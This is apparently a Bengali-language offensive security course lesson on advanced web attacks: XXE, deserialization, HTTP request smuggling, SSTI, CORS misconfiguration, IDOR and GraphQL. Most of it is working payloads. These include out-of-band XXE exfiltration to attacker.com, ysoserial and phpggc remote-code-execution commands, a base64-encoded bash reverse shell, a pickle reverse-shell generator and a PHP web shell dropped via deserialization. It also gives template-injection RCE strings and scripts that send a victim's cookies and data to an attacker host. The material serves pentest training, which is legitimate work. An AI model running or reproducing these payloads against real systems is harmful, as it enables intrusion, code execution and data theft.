# ক্লাস ১৪: Advanced Web — XXE, Deserialization, HTTP Smuggling, SSTI, CORS 🧩

> **লেভেল:** Advanced | **সময়:** ৫ ঘণ্টা | **পূর্বশর্ত:** Web basics, programming, ক্লাস ০৩

---

## 🎯 এই ক্লাসে যা শিখব

- XXE (XML External Entity) injection
- Deserialization attacks (Java, PHP, Python)
- HTTP Request Smuggling
- Server-Side Template Injection (SSTI)
- CORS misconfiguration attacks
- IDOR (Insecure Direct Object Reference)
- GraphQL attacks

---

## 📄 XXE (XML External Entity)

```xml
<!-- ══════════════════════════════════ -->
<!-- BASIC XXE — File read              -->
<!-- ══════════════════════════════════ -->

<!-- Normal XML request: -->
<?xml version="1.0"?>
<stockCheck>
  <productId>1</productId>
</stockCheck>

<!-- XXE: Read local file -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<stockCheck>
  <productId>&xxe;</productId>
</stockCheck>
<!-- Response: root:x:0:0:root:/root:/bin/bash... -->

<!-- Windows file read: -->
<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
<!ENTITY xxe SYSTEM "file:///C:/inetpub/wwwroot/web.config">

<!-- ══════════════════════════════════ -->
<!-- XXE — SSRF                        -->
<!-- ══════════════════════════════════ -->
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
<!ENTITY xxe SYSTEM "http://internal-service/">

<!-- ══════════════════════════════════ -->
<!-- Blind XXE — OOB data exfil        -->
<!-- ══════════════════════════════════ -->
<!-- No response shown? Use OOB!       -->

<!-- Step 1: Host malicious DTD on your server -->
<!-- malicious.dtd: -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?data=%file;'>">
%eval;
%exfil;

<!-- Step 2: XML payload loads your DTD -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % dtd SYSTEM "http://attacker.com/malicious.dtd">
  %dtd;
]>
<stockCheck><productId>1</productId></stockCheck>

<!-- ══════════════════════════════════ -->
<!-- XXE via file upload                -->
<!-- ══════════════════════════════════ -->
<!-- XLSX, DOCX, SVG, etc. are XML-based! -->
<!-- Modify the XML inside: -->
<!-- docx → zip → word/document.xml → inject XXE -->

<!-- SVG XXE: -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text>&xxe;</text>
</svg>
<!-- Upload as profile picture → if rendered → XXE fires! -->
```

```bash
# XXE testing tools
# 1. Burp Suite (manual)
# 2. XXEinjector
git clone https://github.com/enjoiz/XXEinjector
ruby XXEinjector.rb --host=10.10.14.1 --httpport=8083 \
    --file=request.txt --path=/etc/passwd --oob=http

# 3. PayloadsAllTheThings:
# github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE injection
```

---

## 💀 Deserialization Attacks

```bash
# What is serialization?
# Object → Bytes (to save/transmit)
# Deserialization: Bytes → Object
# Vulnerability: Malicious bytes → Malicious object → RCE!

# ══════════════════════════════════════
# JAVA DESERIALIZATION
# ══════════════════════════════════════
# Identification:
# - "rO0AB" in base64 (= 0xACED Java magic bytes)
# - Content-Type: application/x-java-serialized-object
# - Cookie with rO0AB value
# - Header: X-Serialized-Data

# Tool: ysoserial
git clone https://github.com/frohoff/ysoserial

# Generate payload:
java -jar ysoserial.jar CommonsCollections6 'curl http://attacker.com/$(id)' | base64

# Common gadget chains:
# CommonsCollections1-7 (Apache Commons)
# Spring1 (Spring Framework)
# Hibernate1 (Hibernate ORM)
# JRMPClient (RMI exploitation)
# URLDNS (DNS-based detection, safe test)

# Test for vulnerability (DNS):
java -jar ysoserial.jar URLDNS 'http://YOUR_COLLAB.burpcollaborator.net' | base64

# RCE:
java -jar ysoserial.jar CommonsCollections6 'bash -c {echo,YmFzaCAtaSA+Ji9kZXYvdGNwLzEwLjEwLjE0LjEvNDQ0NCAwPiYx}|{base64,-d}|bash' | base64
# YmFzaCAtaSA+Ji9kZXYvdGNwLzEwLjEwLjE0LjEvNDQ0NCAwPiYx = bash -i >&/dev/tcp/10.10.14.1/4444 0>&1

# ══════════════════════════════════════
# PHP DESERIALIZATION
# ══════════════════════════════════════
# PHP uses serialize()/unserialize()
# Serialized format: O:4:"User":2:{s:4:"name";s:5:"admin";s:4:"role";s:4:"user";}

# Vulnerability: Magic methods called automatically
# __wakeup() → called on unserialize
# __destruct() → called when object destroyed
# __toString() → called when printed

# Exploit example:
<?php
class FileManager {
    public $filename = "/tmp/safe.txt";
    public $data = "safe content";

    // Called on unserialize! (if __wakeup exists)
    public function __wakeup() {
        file_put_contents($this->filename, $this->data);
    }
}

// Craft malicious object:
$evil = new FileManager();
$evil->filename = "/var/www/html/shell.php";
$evil->data = "<?php system(\$_GET['cmd']); ?>";
$payload = base64_encode(serialize($evil));
echo $payload;
// Send this as cookie or parameter!

# phpggc (PHP gadget chain tool):
git clone https://github.com/ambionics/phpggc
php phpggc -l   # list gadget chains
php phpggc Laravel/RCE1 'curl http://attacker.com/$(id)'  # generate
php phpggc Symfony/RCE4 system 'id' -b  # base64 output

# ══════════════════════════════════════
# PYTHON PICKLE/YAML
# ══════════════════════════════════════
# Python pickle (never unpickle untrusted data!)
python3 - <<'EOF'
import pickle
import base64
import os

class Exploit(object):
    def __reduce__(self):
        cmd = 'bash -i >& /dev/tcp/10.10.14.1/4444 0>&1'
        return (os.system, (cmd,))

payload = base64.b64encode(pickle.dumps(Exploit()))
print(payload.decode())
EOF
# Send this base64 payload wherever pickle.loads() is called

# PyYAML unsafe loading:
# yaml.load(user_input) → DANGEROUS! (Python < 5.1)
# Payload:
# !!python/object/apply:os.system ["curl http://attacker.com"]
```

---

## 🚇 HTTP Request Smuggling

```bash
# HTTP/1.1: Two headers define body length:
# Content-Length: 100  ← exact bytes
# Transfer-Encoding: chunked  ← split into chunks

# PROBLEM: Frontend ↔ Backend disagree on where request ends
# → Attacker's next request "contaminates" victim's request!

# ══════════════════════════════════════
# CL.TE smuggling (Frontend uses CL, Backend uses TE)
# ══════════════════════════════════════
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED

# Frontend reads 13 bytes: "0\r\n\r\nSMUGGLED"
# Backend reads chunked: "0" = end of chunks
# "SMUGGLED" becomes start of next request!

# ══════════════════════════════════════
# TE.CL smuggling (Frontend uses TE, Backend uses CL)
# ══════════════════════════════════════
POST / HTTP/1.1
Host: target.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0


# ══════════════════════════════════════
# Practical: Capture victim requests
# ══════════════════════════════════════
POST / HTTP/1.1
Host: target.com
Content-Length: 256
Transfer-Encoding: chunked

0

POST /capture HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 300

search=NEXT_VICTIM_REQUEST_CAPTURED_HERE_

# Victim's headers (including cookies!) saved at /capture
# Check: GET /capture → see victim's session!

# Tool: HTTP Request Smuggler (Burp extension)
# Burp Proxy → Extension → HTTP Request Smuggler
# Auto-detect smuggling vulnerabilities

# Turbo Intruder (Burp extension) for timing attacks:
# Send 51 requests rapidly → see response time differences

# Testing: smuggler.py
git clone https://github.com/defparam/smuggler
python3 smuggler.py -u https://target.com -m POST
```

---

## 📝 SSTI (Server-Side Template Injection)

```python
# Template engines process user input as code!
# Jinja2 (Python): {{ 7*7 }} → 49
# Twig (PHP): {{ 7*7 }} → 49
# Freemarker (Java): ${7*7} → 49
# Velocity (Java): #set($x = 7*7) $x → 49
# ERB (Ruby): <%= 7*7 %> → 49

# ══════════════════════════════════════
# DETECTION — try these in user input
# ══════════════════════════════════════
{{7*7}}       → 49  (Jinja2, Twig)
${7*7}        → 49  (Freemarker, Velocity)
<%= 7*7 %>    → 49  (ERB/Smarty)
#{7*7}        → 49  (Ruby)
{{7*'7'}}     → 49 or 7777777 → identifies engine!
              → 49 = Twig
              → 7777777 = Jinja2

# ══════════════════════════════════════
# JINJA2 RCE (Python Flask/Django)
# ══════════════════════════════════════
# Read file:
{{ config.items() }}                # config leak
{{ ''.__class__.__mro__ }}          # class hierarchy
{{ ''.__class__.__mro__[1].__subclasses__() }}  # all classes

# RCE one-liner:
{{ ''.__class__.__mro__[1].__subclasses__()[408]('id', shell=True, stdout=-1).communicate() }}
# [408] index changes by Python version! Find subprocess.Popen:
{{ ''.__class__.__mro__[1].__subclasses__() | selectattr("__name__", "eq", "Popen") | list }}

# Better (using config):
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}

# ══════════════════════════════════════
# TWIG RCE (PHP Symfony/Laravel)
# ══════════════════════════════════════
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

# ══════════════════════════════════════
# FREEMARKER RCE (Java)
# ══════════════════════════════════════
<#assign ex = "freemarker.template.utility.Execute"?new()>
${ex("id")}

# ══════════════════════════════════════
# Tool: tplmap
# ══════════════════════════════════════
git clone https://github.com/epinna/tplmap
python3 tplmap.py -u 'http://target.com/?name=*' --os-shell
```

---

## 🌐 CORS Misconfiguration

```javascript
// CORS: Access-Control-Allow-Origin header controls cross-origin requests
// Misconfigured CORS → steal authenticated data!

// ══════════════════════════════════════
// ATTACK 1: Reflected Origin
// ══════════════════════════════════════
// Server reflects your Origin header as ACAO:

// Request:
GET /api/user-data HTTP/1.1
Host: api.target.com
Origin: https://evil.com
Cookie: session=abc123

// Response:
Access-Control-Allow-Origin: https://evil.com  ← REFLECTS!
Access-Control-Allow-Credentials: true

// Exploit (run on evil.com):
<script>
fetch('https://api.target.com/api/user-data', {
    credentials: 'include'   // sends victim's cookie
})
.then(r => r.text())
.then(data => {
    fetch('https://attacker.com/steal?data=' + btoa(data));
});
</script>
// Victim visits evil.com → their data sent to attacker!

// ══════════════════════════════════════
// ATTACK 2: null Origin
// ══════════════════════════════════════
// ACAO: null → exploit from sandboxed iframe:
<iframe sandbox="allow-scripts allow-top-navigation allow-forms"
        src="data:text/html,
<script>
var req = new XMLHttpRequest();
req.onload = function() { location='http://attacker.com/?data='+btoa(this.responseText); };
req.open('get','https://api.target.com/sensitive',true);
req.withCredentials = true;
req.send();
</script>">
</iframe>

// ══════════════════════════════════════
// ATTACK 3: Subdomain/wildcard bypass
// ══════════════════════════════════════
// ACAO: *.target.com (but also accepts: evil.target.com)
// If subdomain has XSS → CORS bypass:
// XSS on subdomain.target.com → fetch from api.target.com

// ══════════════════════════════════════
// Testing CORS
// ══════════════════════════════════════

# curl test:
curl -H "Origin: https://evil.com" \
     -H "Cookie: session=YOUR_SESSION" \
     -v https://api.target.com/user-data 2>&1 | grep -i "access-control"

# CORScanner:
python3 corscanner.py -u https://target.com -v
```

---

## 🔢 IDOR (Insecure Direct Object Reference)

```bash
# IDOR: Accessing objects by guessing/modifying IDs

# Examples:
# /api/users/123 → change to /api/users/1 (admin!)
# /invoice/download/abc123 → enumerate invoice IDs
# /api/messages?user_id=456 → change to different user ID

# ══════════════════════════════════════
# IDOR TESTING METHODOLOGY
# ══════════════════════════════════════

# Step 1: Find all IDs in the application
# - URL parameters: ?id=, ?user_id=, ?account=
# - Body parameters: {"user_id": 123}
# - Headers: X-User-ID, X-Account-ID
# - Filenames: /uploads/invoice_123.pdf

# Step 2: Create two accounts (attacker + victim)
# victim account ID: 456
# attacker account ID: 789

# Step 3: Access victim's resources as attacker
curl "https://target.com/api/profile?user_id=456" \
    -H "Cookie: session=ATTACKER_SESSION"

# Step 4: Try different ID formats
# Sequential: 1, 2, 3
# GUID: xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx (harder)
# Hash: MD5 of username?

# Step 5: Check indirect references
# POST /api/transfer with {"to_account": "12345"}
# Is 12345 validated against your accounts?

# Tool: Autorize (Burp Extension)
# Auto-tests every request with different session!
```

---

## 📊 GraphQL Attacks

```bash
# GraphQL: API query language

# ══════════════════════════════════════
# INTROSPECTION (discover schema)
# ══════════════════════════════════════
# Get all types and fields:
POST /graphql
{
  "__schema" {
    types {
      name
      fields {
        name
        type { name }
      }
    }
  }
}

# Tool: graphql-voyager (visualize schema)
# Tool: InQL (Burp extension for GraphQL)

# ══════════════════════════════════════
# ATTACK 1: Query batching (DoS + brute force)
# ══════════════════════════════════════
# Send many queries in one request (rate limit bypass!):
POST /graphql
[
  {"query": "mutation { login(user: \"admin\", pass: \"pass1\") { token } }"},
  {"query": "mutation { login(user: \"admin\", pass: \"pass2\") { token } }"},
  {"query": "mutation { login(user: \"admin\", pass: \"pass3\") { token } }"}
]
# 1000 attempts = 1 HTTP request!

# ══════════════════════════════════════
# ATTACK 2: IDOR via GraphQL
# ══════════════════════════════════════
query {
  user(id: 1) {    # try different IDs
    email
    password
    creditCard
  }
}

# ══════════════════════════════════════
# ATTACK 3: SQL/NoSQL injection in GraphQL
# ══════════════════════════════════════
query {
  products(filter: "' OR 1=1--") {
    name
    price
  }
}

# ══════════════════════════════════════
# ATTACK 4: Field suggestions (data leak)
# ══════════════════════════════════════
# GraphQL suggests field names with typos!
query { user { passwor } }
# Response: "Did you mean 'password'?"
# → Fields are leaked even if introspection disabled!
```

---

## 🎩 Pro Tips

```bash
# Tip 1: XXE → LFI via PHP wrappers
# PHP filter (base64 encode):
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">

# Tip 2: SSTI detection in every input
# Always try: {{7*7}}, ${7*7}, <%= 7*7 %>
# In: name, email, search, comments, usernames

# Tip 3: HTTP Smuggling timing
# Use Turbo Intruder for precise timing
# Smuggled requests leave "poison" on frontend

# Tip 4: CORS pre-flight OPTIONS
curl -X OPTIONS https://api.target.com -v \
     -H "Origin: https://evil.com" \
     -H "Access-Control-Request-Method: GET"

# Tip 5: Mass assignment (related to IDOR)
# Registration: {"username": "user", "email": "x@x.com"}
# Add: {"username": "user", "email": "x@x.com", "role": "admin"}
# If server accepts extra fields → privilege escalation!

# Tip 6: Graphql security tools
# graphw00f - detect GraphQL engine
# clairvoyance - enumerate fields without introspection
# graphql-cop - security audit tool
```

---

## ✅ চেকলিস্ট

- [ ] XXE দিয়ে /etc/passwd read করেছি
- [ ] Out-of-band XXE করেছি (malicious DTD hosting)
- [ ] PHP/Java deserialization payload বানিয়েছি
- [ ] SSTI {{7*7}} detect করে RCE করেছি
- [ ] CORS misconfiguration আছে কিনা test করেছি
- [ ] HTTP Smuggling (CL.TE) করেছি
- [ ] GraphQL introspection করেছি
- [ ] PortSwigger Advanced Web Labs complete
